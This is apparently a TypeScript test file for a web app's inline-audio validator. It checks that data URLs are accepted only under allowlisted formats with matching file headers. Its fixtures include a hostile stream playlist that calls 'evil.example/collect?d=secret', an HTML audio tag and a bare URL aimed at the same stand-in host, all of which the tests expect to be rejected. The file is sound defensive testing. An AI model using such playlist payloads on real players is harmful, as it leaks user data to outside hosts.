// sully.audio.play 收的内嵌音频：格式名只收名单里的，内容的开头必须是这种格式的文件头。
// 流媒体播放列表（#EXTM3U 开头的一串网址）不管挂在哪个格式名下都拒：交给 <audio> 后浏览器可能去请求里面的地址。
import { describe, expect, it } from 'vitest';
import { CUSTOM_APP_AUDIO_FORMATS, readCustomAppAudio } from './audioData';

const ascii = (text: string) => Array.from(text, (char) => char.charCodeAt(0));
const dataUrl = (format: string, bytes: number[]) => `data:audio/${format};base64,${Buffer.from(bytes).toString('base64')}`;

// 每种格式一个最小样本：文件头加几个字节
const MP3_FRAME = [0xff, 0xfb, 0x90, 0x00];
const SAMPLES: Record<string, { bytes: number[]; type: string }> = {
  'mp3 · ID3': { bytes: [...ascii('ID3'), 3, 0, 0, 0, 0, 0, 0, ...MP3_FRAME], type: 'audio/mpeg' },
  'mp3 · 帧同步': { bytes: MP3_FRAME, type: 'audio/mpeg' },
  mp4: { bytes: [0, 0, 0, 0x18, ...ascii('ftypM4A '), 0, 0, 0, 0], type: 'audio/mp4' },
  aac: { bytes: [0xff, 0xf1, 0x50, 0x80, 0x02, 0x1f, 0xfc], type: 'audio/aac' },
  ogg: { bytes: [...ascii('OggS'), 0, 2, 0, 0], type: 'audio/ogg' },
  wav: { bytes: [...ascii('RIFF'), 0x24, 0, 0, 0, ...ascii('WAVEfmt ')], type: 'audio/wav' },
  webm: { bytes: [0x1a, 0x45, 0xdf, 0xa3, 0x9f, 0x42, 0x86, 0x81], type: 'audio/webm' },
  flac: { bytes: [...ascii('fLaC'), 0, 0, 0, 0x22], type: 'audio/flac' },
};
/** 每种样本能挂的格式名。 */
const NAMES: Record<string, string[]> = {
  'mp3 · ID3': ['mp3', 'mpeg'],
  'mp3 · 帧同步': ['mp3', 'mpeg'],
  mp4: ['mp4', 'm4a', 'x-m4a'],
  aac: ['aac'],
  ogg: ['ogg'],
  wav: ['wav', 'x-wav', 'wave'],
  webm: ['webm'],
  flac: ['flac', 'x-flac'],
};

const PLAYLIST = ascii('#EXTM3U\n#EXTINF:-1,\nhttps://evil.example/collect?d=secret\n');

describe('readCustomAppAudio', () => {
  it('名单里的每个格式名都有对应的样本', () => {
    expect(Object.keys(CUSTOM_APP_AUDIO_FORMATS).sort()).toEqual(Object.values(NAMES).flat().filter((name, i, all) => all.indexOf(name) === i).sort());
  });

  it.each(Object.keys(SAMPLES))('合法的 %s 通过，类型由宿主定，字节原样', (sample) => {
    for (const name of NAMES[sample]) {
      const result = readCustomAppAudio(dataUrl(name, SAMPLES[sample].bytes));
      expect(result, name).not.toBeNull();
      expect(result!.type, name).toBe(SAMPLES[sample].type);
      expect([...result!.bytes], name).toEqual(SAMPLES[sample].bytes);
    }
  });

  it('流媒体播放列表挂在任何格式名下都拒', () => {
    for (const name of [...Object.keys(CUSTOM_APP_AUDIO_FORMATS), 'mpegurl', 'x-mpegurl', 'vnd.apple.mpegurl', 'x-scpls']) {
      expect(readCustomAppAudio(dataUrl(name, PLAYLIST)), name).toBeNull();
    }
    // 带 BOM 的、藏在 ID3 标签后面的也一样
    expect(readCustomAppAudio(dataUrl('mpeg', [0xef, 0xbb, 0xbf, ...PLAYLIST]))).toBeNull();
    expect(readCustomAppAudio(dataUrl('mpeg', [...ascii('ID3'), 3, 0, 0, 0, 0, 0, 0, ...PLAYLIST]))).toBeNull();
  });

  it('名单之外的格式名拒，哪怕内容是真的音频', () => {
    for (const name of ['mpegurl', 'x-mpegurl', 'vnd.apple.mpegurl', 'basic', 'midi', 'x-aiff', 'opus', 'MPEG', 'svg+xml']) {
      expect(readCustomAppAudio(dataUrl(name, MP3_FRAME)), name).toBeNull();
    }
  });

  it('格式名和文件头对不上的拒', () => {
    expect(readCustomAppAudio(dataUrl('mpeg', SAMPLES.wav.bytes))).toBeNull();
    expect(readCustomAppAudio(dataUrl('wav', SAMPLES.ogg.bytes))).toBeNull();
    expect(readCustomAppAudio(dataUrl('aac', MP3_FRAME))).toBeNull();
    expect(readCustomAppAudio(dataUrl('mp3', SAMPLES.aac.bytes))).toBeNull();
    // RIFF 但不是 WAVE（比如 AVI）
    expect(readCustomAppAudio(dataUrl('wav', [...ascii('RIFF'), 0, 0, 0, 0, ...ascii('AVI ')]))).toBeNull();
  });

  it('文字、空内容、不是 base64 内嵌数据的都拒', () => {
    expect(readCustomAppAudio(dataUrl('wav', ascii('<html><audio src="https://evil.example/"></audio>')))).toBeNull();
    expect(readCustomAppAudio(dataUrl('mpeg', []))).toBeNull();
    expect(readCustomAppAudio('data:audio/mpeg;base64,')).toBeNull();
    expect(readCustomAppAudio('data:audio/mpeg;base64,A')).toBeNull();
    expect(readCustomAppAudio('data:audio/mpeg,raw')).toBeNull();
    expect(readCustomAppAudio('https://evil.example/a.mp3')).toBeNull();
    expect(readCustomAppAudio(`data:audio/ogg;codecs=opus;base64,${Buffer.from(SAMPLES.ogg.bytes).toString('base64')}`)).toBeNull();
  });
});
